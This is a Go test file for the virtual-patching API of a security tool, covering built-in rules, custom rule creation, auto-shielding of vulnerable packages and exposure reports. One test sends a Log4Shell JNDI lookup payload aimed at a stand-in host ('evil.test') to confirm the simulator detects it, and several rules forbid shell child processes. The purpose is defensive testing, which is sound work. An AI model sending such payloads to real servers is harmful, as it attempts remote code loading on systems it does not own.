package main

import (
	"bytes"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"testing"

	"github.com/gin-gonic/gin"

	"sentinel/pkg/agent/posture"
	"sentinel/pkg/common"
	"sentinel/pkg/server/enrichment"
	"sentinel/pkg/server/fleet"
	"sentinel/pkg/server/vpatch"
)

func TestVPatchAPI_EndToEnd(t *testing.T) {
	gin.SetMode(gin.TestMode)
	dir := t.TempDir()

	mgr := vpatch.NewManager(dir)
	kev := vpatch.NewKEVClient(dir, "", nil)
	fleetMgr := fleet.NewManager(dir)
	_ = fleetMgr.SetInventory(fleet.CachedInventory{
		HostID:   "srv-01",
		Hostname: "app01",
		OS:       "linux",
		Packages: []posture.PackageInfo{
			{Name: "apache2", Version: "2.4.49"},
		},
	})

	vs := NewVPatchServer(mgr, kev, fleetMgr, NewAgentStreamManager(), nil)
	router := gin.New()
	api := router.Group("/api/v1")
	vs.SetupRoutes(api)

	// 1. Status endpoint.
	w := httptest.NewRecorder()
	req, _ := http.NewRequest(http.MethodGet, "/api/v1/vpatch/status", nil)
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("GET /status returned %d: %s", w.Code, w.Body.String())
	}

	// 2. Rules list includes built-ins.
	w = httptest.NewRecorder()
	req, _ = http.NewRequest(http.MethodGet, "/api/v1/vpatch/rules", nil)
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("GET /rules returned %d: %s", w.Code, w.Body.String())
	}
	var listResp struct {
		Count int `json:"count"`
	}
	_ = json.Unmarshal(w.Body.Bytes(), &listResp)
	if listResp.Count < 10 {
		t.Fatalf("expected >= 10 built-in rules, got %d", listResp.Count)
	}

	// 3. Payload simulator detects Log4Shell.
	testBody, _ := json.Marshal(map[string]interface{}{
		"rule_id": "vp-cve-2021-44228-log4shell",
		"method":  "GET",
		"uri":     "/api/login",
		"headers": map[string]string{"User-Agent": "${jndi:ldap://evil.test/x}"},
	})
	w = httptest.NewRecorder()
	req, _ = http.NewRequest(http.MethodPost, "/api/v1/vpatch/test", bytes.NewReader(testBody))
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("POST /test returned %d: %s", w.Code, w.Body.String())
	}
	var testResp vpatch.TestResult
	_ = json.Unmarshal(w.Body.Bytes(), &testResp)
	if !testResp.Matched {
		t.Fatalf("expected payload simulator match, got %+v", testResp)
	}

	// 4. Create custom rule, update it, and delete it.
	newRule := common.VirtualPatchRule{
		Name:     "Custom ERP Shield",
		CVEID:    "CVE-2026-1234",
		Severity: "critical",
		Category: "http_waf",
		Enabled:  true,
		Mode:     "enforce",
		HTTPShield: &common.HTTPShieldConfig{
			Patterns: []common.HTTPPatternRule{
				{ID: "p1", Name: "Admin Bypass", Target: "uri", MatchType: "contains", Pattern: "/internal/exec"},
			},
		},
	}
	raw, _ := json.Marshal(newRule)
	w = httptest.NewRecorder()
	req, _ = http.NewRequest(http.MethodPost, "/api/v1/vpatch/rules", bytes.NewReader(raw))
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusCreated {
		t.Fatalf("POST /rules returned %d: %s", w.Code, w.Body.String())
	}
	var createdResp struct {
		Rule common.VirtualPatchRule `json:"rule"`
	}
	_ = json.Unmarshal(w.Body.Bytes(), &createdResp)

	// Delete custom rule.
	w = httptest.NewRecorder()
	req, _ = http.NewRequest(http.MethodDelete, "/api/v1/vpatch/rules/"+createdResp.Rule.ID, nil)
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("DELETE /rules/:id returned %d: %s", w.Code, w.Body.String())
	}

	// 5. Exposure report flags apache2 against built-in shield.
	w = httptest.NewRecorder()
	req, _ = http.NewRequest(http.MethodGet, "/api/v1/vpatch/exposure", nil)
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("GET /exposure returned %d: %s", w.Code, w.Body.String())
	}
	var expResp vpatch.ExposureReport
	_ = json.Unmarshal(w.Body.Bytes(), &expResp)
	if expResp.TotalFindings == 0 {
		t.Fatalf("expected apache2 exposure finding, got %+v", expResp)
	}
}

func TestAutoShieldAPI_EndToEnd(t *testing.T) {
	gin.SetMode(gin.TestMode)
	dir := t.TempDir()

	mgr := vpatch.NewManager(dir)
	kev := vpatch.NewKEVClient(dir, "", nil)
	fleetMgr := fleet.NewManager(dir)
	_ = fleetMgr.SetInventory(fleet.CachedInventory{
		HostID:   "debian13-127215c440dc",
		Hostname: "debian13",
		OS:       "linux",
		Packages: []posture.PackageInfo{
			{Name: "dash", Version: "0.5.12-12", Ecosystem: "Debian", Source: "dpkg"},
			{Name: "accountsservice", Version: "23.13.9-7", Ecosystem: "Debian", Source: "dpkg"},
			{Name: "libssl3t64", Version: "3.5.0-1", Ecosystem: "Debian", Source: "dpkg"},
		},
		Vulnerabilities: []enrichment.PackageVulnerability{
			{Package: "dash", Version: "0.5.12-12", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2026-102473"}},
			{Package: "accountsservice", Version: "23.13.9-7", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2025-9001"}},
			{Package: "libssl3t64", Version: "3.5.0-1", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2025-1111"}},
		},
	})

	vs := NewVPatchServer(mgr, kev, fleetMgr, NewAgentStreamManager(), nil)
	router := gin.New()
	api := router.Group("/api/v1")
	vs.SetupRoutes(api)

	body, _ := json.Marshal(map[string]interface{}{"mode": "enforce"})
	w := httptest.NewRecorder()
	req, _ := http.NewRequest(http.MethodPost, "/api/v1/vpatch/auto-shield/debian13-127215c440dc", bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("POST /auto-shield returned %d: %s", w.Code, w.Body.String())
	}
	var shieldResp vpatch.AutoShieldResult
	if err := json.Unmarshal(w.Body.Bytes(), &shieldResp); err != nil {
		t.Fatalf("decode auto-shield response failed: %v", err)
	}
	if shieldResp.PatchRequiredPackages != 1 || shieldResp.ShieldedPackages != 2 || shieldResp.CreatedRules != 2 {
		t.Fatalf("expected 1 patch_required, 2 shielded packages and 2 rules, got %+v", shieldResp)
	}

	// Verify exposure report shows 1 exposed (dash requires OS patch) and >=2 shielded.
	w = httptest.NewRecorder()
	req, _ = http.NewRequest(http.MethodGet, "/api/v1/vpatch/exposure", nil)
	router.ServeHTTP(w, req)
	var expResp vpatch.ExposureReport
	_ = json.Unmarshal(w.Body.Bytes(), &expResp)
	if expResp.TotalExposed != 1 || expResp.TotalShielded < 2 {
		t.Fatalf("expected 1 exposed (dash) and >=2 shielded after auto-shield, got %+v", expResp)
	}
}

func TestVPatchAPI_PrunesEmptyParentLegacyAutoRules(t *testing.T) {
	gin.SetMode(gin.TestMode)
	dir := t.TempDir()

	legacy := []common.VirtualPatchRule{
		{
			ID:           "vp-auto-debian13-127215c-7zip",
			Name:         "Escudo CVE: 7zip (debian13-127215c440dc)",
			Severity:     "high",
			Category:     "runtime_guard",
			Enabled:      false,
			Mode:         "enforce",
			TargetHosts:  []string{"debian13-127215c440dc"},
			RuntimeGuard: &common.RuntimeGuardConfig{ParentProcesses: []string{}, ForbiddenChildren: []string{"sh"}},
		},
		{
			ID:           "vp-auto-debian13-127215c-aide",
			Name:         "Escudo CVE: aide (debian13-127215c440dc)",
			Severity:     "high",
			Category:     "runtime_guard",
			Enabled:      false,
			Mode:         "enforce",
			TargetHosts:  []string{"debian13-127215c440dc"},
			RuntimeGuard: &common.RuntimeGuardConfig{ParentProcesses: []string{}, ForbiddenChildren: []string{"sh"}},
		},
		{
			ID:           "vp-auto-debian13-127215c-anacron",
			Name:         "Escudo CVE: anacron (debian13-127215c440dc)",
			Severity:     "high",
			Category:     "runtime_guard",
			Enabled:      false,
			Mode:         "enforce",
			TargetHosts:  []string{"debian13-127215c440dc"},
			RuntimeGuard: &common.RuntimeGuardConfig{ParentProcesses: []string{}, ForbiddenChildren: []string{"sh"}},
		},
		{
			ID:           "vp-auto-debian13-127215c-dash",
			Name:         "Escudo CVE: dash (debian13-127215c440dc)",
			Severity:     "high",
			Category:     "runtime_guard",
			Enabled:      false,
			Mode:         "enforce",
			TargetHosts:  []string{"debian13-127215c440dc"},
			RuntimeGuard: &common.RuntimeGuardConfig{ParentProcesses: []string{}, ForbiddenChildren: []string{"sh"}},
		},
	}
	raw, err := json.MarshalIndent(legacy, "", "  ")
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "vpatch_rules.json"), raw, 0o644); err != nil {
		t.Fatal(err)
	}

	mgr := vpatch.NewManager(dir)
	kev := vpatch.NewKEVClient(dir, "", nil)
	vs := NewVPatchServer(mgr, kev, fleet.NewManager(dir), NewAgentStreamManager(), nil)
	router := gin.New()
	vs.SetupRoutes(router.Group("/api/v1"))

	w := httptest.NewRecorder()
	req, _ := http.NewRequest(http.MethodGet, "/api/v1/vpatch/rules", nil)
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("GET /rules returned %d: %s", w.Code, w.Body.String())
	}
	var resp struct {
		Rules []common.VirtualPatchRule `json:"rules"`
	}
	if err := json.Unmarshal(w.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode rules failed: %v", err)
	}
	for _, r := range resp.Rules {
		if err := common.ValidateVirtualPatchRule(r); err != nil {
			t.Fatalf("GET /rules returned invalid rule %q: %v", r.ID, err)
		}
	}

	// Verify a remaining rule can be updated via PUT without validation errors.
	if len(resp.Rules) == 0 {
		t.Fatal("expected built-in rules to remain")
	}
	target := resp.Rules[0]
	target.Enabled = true
	body, _ := json.Marshal(target)
	w = httptest.NewRecorder()
	req, _ = http.NewRequest(http.MethodPut, "/api/v1/vpatch/rules/"+target.ID, bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("PUT /rules/%s returned %d: %s", target.ID, w.Code, w.Body.String())
	}
}
